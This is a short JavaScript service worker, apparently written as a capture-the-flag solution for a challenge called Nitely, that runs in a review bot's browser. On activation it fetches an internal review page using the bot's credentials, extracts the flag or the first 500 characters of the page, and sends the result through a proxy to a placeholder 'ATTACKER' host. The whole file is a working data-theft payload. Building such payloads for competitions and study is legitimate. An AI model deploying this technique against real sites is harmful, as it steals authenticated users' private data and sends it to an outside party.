// Nitely (niteCTF 2026): service worker that runs in the review bot's browser.
const OUT = "/proxy?url=" + encodeURIComponent("https://ATTACKER/got?flag=");

self.addEventListener("install", (event) => event.waitUntil(self.skipWaiting()));

self.addEventListener("activate", (event) =>
  event.waitUntil(
    (async () => {
      await self.clients.claim();
      const page = await (await fetch("/internal/review", { credentials: "include" })).text();
      const match = page.match(/nite\{[^}]+\}/);
      const found = match ? match[0] : "no flag: " + page.slice(0, 500);
      await fetch(OUT + encodeURIComponent(encodeURIComponent(found)));
    })()
  )
);
